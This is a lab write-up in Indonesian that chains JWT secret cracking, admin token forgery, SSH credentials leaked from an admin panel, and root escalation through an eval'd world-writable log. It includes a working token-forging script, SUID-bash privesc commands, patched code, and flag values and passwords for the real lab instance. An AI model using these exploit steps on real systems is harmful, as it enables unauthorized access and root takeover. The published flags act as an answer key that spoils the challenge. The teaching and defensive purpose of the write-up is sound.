# Writeup — Lab 04: Infiltrator — JWT Cracking → Admin Panel → SSH → Root

**Tingkat:** Mudah–Sedang · **Target lokal:** `http://127.0.0.1:8004` (patched: `http://127.0.0.1:8014`) · **Target asli:** instance HackerDNA *Infiltrator* (`http://<IP_LAB>`) · **Modul:** Web & API Security + Linux Privilege Escalation

Lab ini adalah **rantai empat tahap** dengan **dua flag** (user & root). Setiap
tahap membuka kunci tahap berikutnya — persis pola yang sama dengan Lab 03,
tetapi kali ini masuknya lewat kelemahan **JWT** dan berakhir di **root shell**.

> **Dua mode pengerjaan:**
> 1. **Lab lokal repo ini** (sudah tersedia): `labs/04-infiltrator/`, dijalankan
>    dengan `./setup.sh`. Login web `user` / `password123`, wordlist
>    `labs/04-infiltrator/wordlist.txt`, akun Linux `ctf` dibuat otomatis
>    (password muncul di panel admin).
> 2. **Lab asli HackerDNA "Infiltrator"**: langkahnya sama, hanya host/flag
>    berbeda (UUID) dan koneksi SSH ke `ctf.cybersec-corp.hdna`.

---

## Peta serangan

```
[1] Recon app Flask + login user
        │  dapat cookie JWT (HS256)
        ▼
[2] Decode JWT → lihat klaim role=user
        │  crack secret offline (rockyou)
        ▼
[3] Forge token role=admin → buka /admin
        │  panel admin bocorkan kredensial SSH
        ▼
[4] SSH sebagai ctf → baca flag user
        │  privesc: cron root mengeksekusi log world-writable
        ▼
[5] Inject perintah ke log → SUID bash → root → flag root
```

| Flag | Lokasi | Nilai lab lokal (repo ini) | Nilai instance HackerDNA |
| :--- | :--- | :--- | :--- |
| User | `/home/ctf/flag-user.txt` | `FLAG{jwt_weak_secret_to_admin_panel_c4a1e3d9}` | `4ba2f557-c4fb-429e-4a18-89513f62eb25` |
| Root | `/root/flag-root.txt` | `FLAG{world_writable_log_eval_to_root_59f2b7c1}` | `785fe977-4ddd-4fe7-62e7-4c347a4fe172` |

---

## Tahap 1 — Recon & login user biasa

Target membuka layanan **HTTP** (lab lokal: port **8004**; lab asli: port 80)
dan **SSH 22** (lab lokal bisa juga lewat `su - ctf` di VM yang sama).

```bash
# lab asli
nmap -sV -p- <IP_LAB>
# lab lokal: cukup buka http://127.0.0.1:8004
```

Buka alamat target di browser, lalu login dengan akun biasa
(`user` / `password123`). Setelah login, perhatikan **DevTools →
Network → Cookies**: ada cookie `token` berisi JWT.

```http
Cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

Cek juga halaman `/dashboard` (khusus user) dan `/admin` (ditolak untuk user
biasa). Tidak perlu langsung menyerang — catat dulu endpoint dan bentuk
tokennya.

---

## Tahap 2 — Decode JWT

JWT terdiri dari tiga bagian dipisah titik: `header.payload.signature`,
masing-masing **base64url** (bukan enkripsi — siapa pun bisa membacanya).

```bash
echo 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9' | base64 -d
# {"alg":"HS256","typ":"JWT"}

echo 'eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciIsImV4cCI6MTc5NzUxOTE3Mn0' | base64 -d
# {"username":"user","role":"user","exp":1797519172}
```

Payload asli:

```json
{"username": "user", "role": "user", "exp": 1797519172}
```

Tiga hal penting yang langsung terlihat:

1. **`alg: HS256`** — simetris. Siapa pun yang punya secret bisa membuat
   signature valid.
2. **`role` ada di payload** — dan aplikasi memakainya untuk otorisasi.
   Kalau server tidak memverifikasi ulang, kita bisa mengubahnya menjadi
   `admin`.
3. **`exp`** — token punya masa berlaku; saat forge nanti, set `exp` baru.

Masalahnya tinggal satu: **secret HS256**. Karena verifikasi bisa dilakukan
offline, secret lemah bisa di-crack dari wordlist.

---

## Tahap 3 — Crack secret JWT (offline)

Simpan token user ke `token.txt`, lalu crack HMAC-SHA256 dengan wordlist umum:

```bash
# Hashcat (mode 16500 = JWT HS256) — wordlist lokal repo atau rockyou
hashcat -a 0 -m 16500 token.txt labs/04-infiltrator/wordlist.txt
hashcat -m 16500 token.txt rockyou.txt

# Alternatif: jwt_tool
python3 jwt_tool.py token.txt -C -d labs/04-infiltrator/wordlist.txt
```

Dengan `wordlist.txt` atau `rockyou.txt`, secret muncul dalam hitungan
detik/menit:

```
!!!secret!!!
```

**Kenapa bisa?** HS256 menandatangani `header.payload` dengan secret yang
sama untuk verifikasi. Penyerang bisa mencoba kandidat secret secara lokal
tanpa menyentuh server. Secret yang berasal dari kata sandi umum/korpus bocor
tidak punya cukup entropi.

---

## Tahap 4 — Forge token admin

Setelah secret diketahui, buat token baru dengan `role=admin` (dan `exp` baru
agar tidak langsung ditolak):

```python
import hmac, hashlib, base64, json, time

b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()

header  = b64(json.dumps({"alg": "HS256", "typ": "JWT"},
                         separators=(",", ":")).encode())
payload = b64(json.dumps({"username": "admin", "role": "admin",
                          "exp": int(time.time()) + 86400},
                         separators=(",", ":")).encode())
sig     = b64(hmac.new(b"!!!secret!!!",
                       (header + "." + payload).encode(),
                       hashlib.sha256).digest())

print(header + "." + payload + "." + sig)
```

Token siap pakai:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiZXhwIjoxNzk3NjA1MDIwfQ.ne5x0U2ZbxBcGOQHuKpd7E-kcj-0SSfwjaF8S1qbRvc
```

Ganti cookie di browser (DevTools → Console):

```javascript
document.cookie = "token=<TOKEN_ADMIN>; path=/"
```

atau langsung dengan curl (ganti alamat dengan `http://127.0.0.1:8004` untuk
lab lokal):

```bash
curl -i -H "Cookie: token=<TOKEN_ADMIN>" http://127.0.0.1:8004/admin
```

Halaman admin terbuka. **Broken access control** terkonfirmasi: server
mempercayai klaim `role` dari token tanpa pengecekan sisi server.

---

## Tahap 5 — Panel admin membocorkan kredensial SSH

Halaman `/admin` menampilkan panel "System Administration Panel" berisi
**kredensial SSH production**:

**Lab lokal (repo ini):**

```
Host:     127.0.0.1
Port:     22
Username: ctf
Password: 1nfiltr4tor_Ctf_2026
```

**Instance HackerDNA asli:**

```
Host:     ctf.cybersec-corp.hdna
Port:     22
Username: ctf
Password: gzCxliaIr26MDS3ppbRSnCrNgOcR5ppM
```

Kredensial bocor di halaman admin adalah temuan besar: satu kelemahan web
langsung memberi akses ke sistem operasi.

Catatan koneksi lab lokal: `setup.sh` membuat akun Linux `ctf`. Kalau `sshd`
aktif, pakai `ssh ctf@127.0.0.1`; kalau tidak, dari terminal VM yang sama
gunakan:

```bash
su - ctf
# masukkan password dari panel admin
```

Untuk instance HackerDNA asli, hostname `ctf.cybersec-corp.hdna` adalah host
internal lab. Kalau tidak resolve, pakai IP lab langsung atau tambahkan ke
hosts file (`<IP_LAB> ctf.cybersec-corp.hdna`), lalu `ssh ctf@<IP_LAB>`.

---

## Tahap 6 — Ambil flag user

```bash
id; whoami; hostname
ls -la
cat /home/ctf/flag-user.txt
```

```
# lab lokal
FLAG{jwt_weak_secret_to_admin_panel_c4a1e3d9}

# instance HackerDNA asli
4ba2f557-c4fb-429e-4a18-89513f62eb25
```

---

## Tahap 7 — Enumerasi privesc

```bash
sudo -l
ps aux
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron 2>/dev/null
ls -la /usr/local/bin
# nama file berbeda: lab lokal = cyber-ctf-log-watcher.sh, HackerDNA = log_watcher.sh
cat /usr/local/bin/cyber-ctf-log-watcher.sh 2>/dev/null || cat /usr/local/bin/log_watcher.sh
ls -la /var/log/cyber-ctf-04.log 2>/dev/null || ls -la /var/log/custom.log
```

Temuan kunci:

1. `sudo -l` → user `ctf` tidak punya hak sudo (bukan jalurnya).
2. `ps aux` → ada proses **root** yang menjalankan watcher:

   ```
   9  root  sudo /usr/local/bin/cyber-ctf-log-watcher.sh
   10 root  {cyber-ctf-log-watcher.sh} /bin/bash /usr/local/bin/...
   79 root  sleep 30
   ```

   Watcher berjalan sebagai root dan bangun setiap **30 detik**.
3. File log **world-writable**:

   ```
   -rw-rw-rw- 1 root root 0 ... /var/log/cyber-ctf-04.log   # lokal
   -rw-rw-rw- 1 root root 0 ... /var/log/custom.log         # HackerDNA
   ```

4. Isi watcher kira-kira `eval` tiap baris log:

   ```bash
   while IFS= read -r line; do
       eval "$line"
   done < "$LOG"
   ```

Setiap baris file log yang bisa ditulis user dieksekusi sebagai **root**
lewat `eval`. Ini command injection klasik.

---

## Tahap 8 — Exploit → root → flag root

Karena watcher membaca tiap 30 detik, **timing penting**: setelah menulis
payload, tunggu satu siklus penuh sebelum menjalankannya.

```bash
# nama log: lokal = /var/log/cyber-ctf-04.log, HackerDNA = /var/log/custom.log
LOG=/var/log/cyber-ctf-04.log

# 1. Tulis payload perintah
echo 'chmod u+s /bin/bash' > "$LOG"

# 2. Tunggu siklus watcher (sleep 30)
sleep 35

# 3. Pastikan bit SUID terpasang: -rwsr-sr-x
ls -la /bin/bash

# 4. Pakai SUID bash
/bin/bash -p
id
# uid=1000(ctf) ... euid=0(root) egid=0(root)

# 5. Ambil flag root (pakai path lengkap; cwd masih /home/ctf)
cat /root/flag-root.txt
```

```
# lab lokal
FLAG{world_writable_log_eval_to_root_59f2b7c1}

# instance HackerDNA asli
785fe977-4ddd-4fe7-62e7-4c347a4fe172
```

**Kesalahan yang sering terjadi:** langsung menjalankan `/bin/bash -p` setelah
`echo`. Saat itu SUID belum terpasang, sehingga `id` masih `uid=1000(ctf)` dan
pembacaan `/root/flag-root.txt` ditolak. Solusi: `sleep 35` lalu cek
`ls -la /bin/bash` dulu.

Payload alternatif (tidak mengubah `/bin/bash` global):

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > /var/log/cyber-ctf-04.log
sleep 35
/tmp/rootbash -p
```

> Catatan `eval` akan mengeksekusi `cp ...; chmod ...` karena `;` ikut
> dieksekusi shell — cocok untuk watcher yang mengeval tiap baris.
> Setelah selesai, jalankan `./cleanup.sh` di repo ini untuk mencabut SUID,
> menghapus `/tmp/rootbash`, watcher, akun `ctf`, dan flag lab.

---

## Rantai kelemahan

| # | Kelemahan | Dampak | Kategori |
| :---: | :--- | :--- | :--- |
| 1 | **Secret JWT lemah** (`!!!secret!!!`) | Forge token siapa pun | A02 Cryptographic Failures / API2 |
| 2 | **Klaim `role` dipercaya dari client** | Eskalasi user → admin | A01 Broken Access Control / API5 |
| 3 | **Kredensial SSH bocor di panel admin** | Akses penuh ke server | A01 / A07 |
| 4 | **Cron root `eval` file log world-writable** | Command injection → root | A03 Injection · Privesc |
| 5 | **Layanan berjalan sebagai root** | Dampak eskalasi maksimal | Konfigurasi sistem |

**Yang penting dipahami peserta:** JWT crack saja tidak memberi root. Rantai
ini butuh: `crack JWT → forge admin → baca kredensial → SSH → temukan cron →
inject`. Sama seperti Lab 03, ini latihan *chaining*.

---

## Perbaikan (versi patched)

| Tahap | Fix |
| :---: | :--- |
| 1–2 | Secret JWT **acak panjang** (≥ 256-bit, `secrets.token_urlsafe(32)`), disimpan di env/secret manager, bukan passphrase |
| 2 | Jangan percaya klaim `role` dari token untuk otorisasi; ambil role dari database sisi server, atau pakai opaque session |
| 2 | Validasi `alg` yang diizinkan (tolak `none`/alg lain), cek `exp`, `iss`, `aud` |
| 3 | Jangan pernah menampilkan kredensial SSH di UI admin; gunakan password vault / rotasi otomatis |
| 4 | Jangan `eval` isi file. Parse log secara ketat (regex/JSON), jalankan watcher sebagai user non-root, `chmod 600` file log |
| 5 | Jalankan layanan web & watcher sebagai user khusus non-privileged; `chmod 600` flag root |

Contoh watcher yang aman (bukan `eval`):

```bash
#!/bin/bash
# Jalankan sebagai user non-root; log hanya bisa dibaca root
while IFS= read -r line; do
    case "$line" in
        *'[ALERT]'*) logger -t logwatcher "$line" ;;   # hanya catat, tidak eksekusi
        *) ;;                                           # abaikan
    esac
done < /var/log/custom.log
```

Contoh verifikasi JWT yang benar di Flask (garis besar):

```python
# Secret acak, bukan dari kamus
app.config["JWT_SECRET"] = os.environ["JWT_SECRET"]  # 32+ byte acak

# Saat otorisasi role, query database — bukan dari token
role = db.get_user_role(user_id_from_token)
if role != "admin":
    abort(403)
```

---

## Implementasi lokal di repo ini (sudah tersedia)

Lab ini sudah ditambahkan ke `cyber-ctf` mengikuti pola Lab 01–03
(Python 3 stdlib, tanpa pip/Docker):

| Komponen | Lokasi |
| :--- | :--- |
| Web vulnerable (port 8004) | `labs/04-infiltrator/vulnerable/app.py` |
| Web patched (port 8014) | `labs/04-infiltrator/patched/app.py` |
| Wordlist crack | `labs/04-infiltrator/wordlist.txt` |
| Akun Linux `ctf` + flag + watcher root | dibuat `setup.sh` (lewati dengan `--no-privesc`) |
| Pembersihan akun/watcher/flag | `cleanup.sh` |
| Verifikasi otomatis | `python3 solution/solve_all.py 4` (11 cek) |

**Versi vulnerable** (`labs/04-infiltrator/vulnerable/app.py`):
- `POST /login` → `user/password123` → set cookie `token` berisi JWT HS256
  dengan payload `{"username": "user", "role": "user", "exp": ...}` dan
  secret lemah `!!!secret!!!`.
- `GET /admin` → hanya mengecek `role == "admin"` dari klaim token (tanpa
  cek server-side), lalu menampilkan kredensial SSH `ctf`.

**Versi patched** (`labs/04-infiltrator/patched/app.py`):
- Secret acak 256-bit per start (`secrets.token_hex(32)`), tidak ada di
  wordlist.
- Token hanya menyimpan `sub` (username); role dilihat dari data server-side.
- Validasi `alg` hanya `HS256`, signature, dan `exp`; tolak `alg=none`.
- Panel admin tidak pernah menampilkan kredensial SSH.

**Bagian OS (privesc)** yang dibuat `setup.sh`:
- User Linux `ctf` (password `1nfiltr4tor_Ctf_2026`, sama dengan panel admin).
- `/home/ctf/flag-user.txt` (mode `640`) dan `/root/flag-root.txt` (mode `600`).
- `/usr/local/bin/cyber-ctf-log-watcher.sh` jalan sebagai root, tidur 30 detik,
  lalu `eval` tiap baris `/var/log/cyber-ctf-04.log` (mode `666`).
- `cleanup.sh` menghentikan watcher, mencabut SUID `/bin/bash`, menghapus
  `/tmp/rootbash`, watcher, log, flag root, dan akun `ctf`.

### Hint bertahap untuk fasilitator

| Level | Hint |
| :---: | :--- |
| 1 | "Setelah login, lihat cookie/Network. Ada tiga bagian dipisah titik — coba decode." |
| 2 | "HS256 itu simetris. Kalau secret-nya ada di kamus, bisa dicoba offline dengan hashcat/jwt_tool." |
| 3 | "Kalau kamu bisa mengubah `role` lalu menandatangani ulang, halaman apa yang terbuka?" |
| 4 | "Halaman admin menyimpan sesuatu yang bukan sekadar teks." |
| 5 | "Setelah SSH, cek proses yang jalan sebagai root dan file yang bisa kamu tulis." |
| 6 | "Watcher tidur 30 detik. Setelah menulis payload, tunggu — lalu cek bit SUID `ls -la /bin/bash`." |

---

## Pelajaran untuk lomba

1. **JWT bukan enkripsi.** Payload selalu bisa dibaca; jangan taruh rahasia
   atau keputusan otorisasi di sana tanpa verifikasi server.
2. **HS256 = kekuatan secret.** Secret harus acak penuh, bukan kata sandi.
   Secret lemah bisa di-crack offline tanpa terdeteksi.
3. **Otorisasi harus di server.** Ubah klaim role dan coba akses endpoint
   admin — selalu uji ini saat melihat JWT.
4. **Kebocoran kecil berantai menjadi besar.** Kredensial di panel admin
   mengubah bug web menjadi akses OS.
5. **Enumerasi Linux: proses root + file writable = privesc.** `ps aux`,
   `cron`, `ls -la` file log/tmp adalah langkah pertama.
6. **Timing cron itu nyata.** Watcher periodik butuh satu siklus; verifikasi
   efeknya (SUID) sebelum lanjut. Jangan buru-buru menyimpulkan gagal.

---

## Referensi

- Lab HackerDNA "Infiltrator": https://hackerdna.com/labs/infiltrator
- OWASP Top 10: A01 Broken Access Control, A02 Cryptographic Failures,
  A03 Injection, A07 Identification and Authentication Failures
- OWASP API Security Top 10: API2 Broken Authentication, API5 BFLA
